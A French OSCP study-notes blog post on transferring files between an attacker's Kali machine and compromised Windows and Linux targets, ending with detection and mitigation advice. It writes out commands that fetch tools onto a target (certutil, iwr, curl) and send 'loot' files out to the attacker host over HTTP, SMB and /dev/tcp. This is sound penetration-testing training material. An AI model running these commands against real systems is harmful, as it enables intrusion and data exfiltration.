---
lang: fr
title: "Transférer des fichiers entre Kali, Linux et Windows"
permalink: /posts/moving-files-between-kali-linux-and-windows/
date: 2026-12-27 10:00:00 +0100
categories: [OSCP Notes, File Transfer]
tags: [oscp, file-transfer, windows, linux]
description: "HTTP, SMB, SSH et texte brut : lequel choisir, dans les deux sens, et comment vérifier que le fichier est arrivé entier."
---

## Quand l'utiliser

Dès que vous avez un shell et qu'il faut apporter un outil sur la cible, ou en rapporter un fichier. Ici, `10.10.14.5` est votre machine.

## Commandes rapides

Servez un dossier de votre côté :

```bash
mkdir -p ~/share && cd ~/share
python3 -m http.server 80
```

Télécharger sous Windows, de trois façons indépendantes :

```powershell
iwr http://10.10.14.5/tool.exe -OutFile C:\Users\Public\tool.exe -UseBasicParsing
curl.exe -o C:\Users\Public\tool.exe http://10.10.14.5/tool.exe
certutil -urlcache -split -f http://10.10.14.5/tool.exe C:\Users\Public\tool.exe
```

Télécharger sous Linux :

```bash
wget http://10.10.14.5/tool -O /tmp/tool
curl http://10.10.14.5/tool -o /tmp/tool
```

Comparez toujours les empreintes, d'un côté et de l'autre :

```bash
sha256sum tool.exe
```

```powershell
Get-FileHash C:\Users\Public\tool.exe
```

## Comment ça marche

Le sens du transfert décide de qui lance le serveur. Le plus souvent, c'est vous, car la cible sort plus facilement que vous n'entrez.

| Situation | Méthode |
|---|---|
| HTTP sort | serveur web, le plus simple |
| De Windows à Windows, ou réseau interne | SMB |
| Vous avez un accès SSH | `scp` |
| Session WinRM | `upload` et `download` dans evil-winrm |
| Seul le texte passe | Base64 |
| Pas de route directe | les mêmes méthodes, à travers un [tunnel Ligolo-ng](/posts/pivoting-with-ligolo-ng/) |

### Rapporter un fichier

`http.server` ne fait qu'envoyer. Pour recevoir :

```bash
pipx install uploadserver
uploadserver 8000
```

```powershell
curl.exe -X POST http://10.10.14.5:8000/upload -F "files=@C:\Users\Public\loot.zip"
```

### SMB

Donnez un nom d'utilisateur et un mot de passe au partage : les versions récentes de Windows refusent l'accès invité.

```bash
impacket-smbserver share ~/share -smb2support -username lab -password lab
```

```bat
net use \\10.10.14.5\share /user:lab lab
copy \\10.10.14.5\share\tool.exe C:\Users\Public\
copy C:\Users\Public\loot.zip \\10.10.14.5\share\
net use \\10.10.14.5\share /delete
```

### SSH et netcat

```bash
scp tool user@10.10.10.20:/tmp/
scp user@10.10.10.20:/tmp/loot.zip .
```

Sans SSH, écoutez de votre côté (première ligne), puis envoyez depuis la cible avec Bash seul (seconde ligne) :

```bash
nc -lvnp 4444 > loot.zip
cat loot.zip > /dev/tcp/10.10.14.5/4444
```

### Quand seul le texte passe

```bash
base64 -w 0 tool.exe > tool.b64
```

```powershell
[IO.File]::WriteAllBytes("C:\Users\Public\tool.exe", [Convert]::FromBase64String("<BASE64>"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Users\Public\loot.zip"))
```

Une ligne de commande `cmd.exe` s'arrête à 8 191 caractères : c'est pour les petits fichiers, ou pour un envoi par morceaux.

## Erreurs fréquentes

- **`curl` dans Windows PowerShell.** C'est un alias d'`Invoke-WebRequest`. Écrivez `curl.exe`.
- **Un fichier de 0 octet, ou trop petit.** Le téléchargement a enregistré une page d'erreur, ou s'est arrêté. Vérifiez l'empreinte avant de chercher une autre cause.
- **Servir votre dossier personnel.** Tout son contenu devient lisible sur le réseau. Utilisez un dossier dédié.
- **Un dossier où vous ne pouvez pas écrire.** `C:\Users\Public` et `/tmp` sont de bons choix par défaut. `/dev/shm` dépanne si `/tmp` interdit l'exécution.
- **32 ou 64 bits.** Un outil qui refuse de démarrer est peut-être arrivé intact, mais pour une autre architecture.

## Détection et atténuation

- Filtrer le trafic sortant : un serveur n'a aucune raison de joindre n'importe quelle adresse en HTTP ou en SMB.
- Surveiller `certutil`, `bitsadmin` et PowerShell quand ils téléchargent des fichiers, et les programmes lancés depuis des dossiers publics ou temporaires.
- Activer la journalisation des blocs de script PowerShell (événement 4104).
- Utiliser le contrôle d'applications (WDAC ou AppLocker) pour qu'un fichier transféré ne puisse pas s'exécuter.

## Références

- [uploadserver](https://github.com/Densaugeo/uploadserver)
- [LOLBAS](https://lolbas-project.github.io/)
- [MITRE ATT&CK T1105 : Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
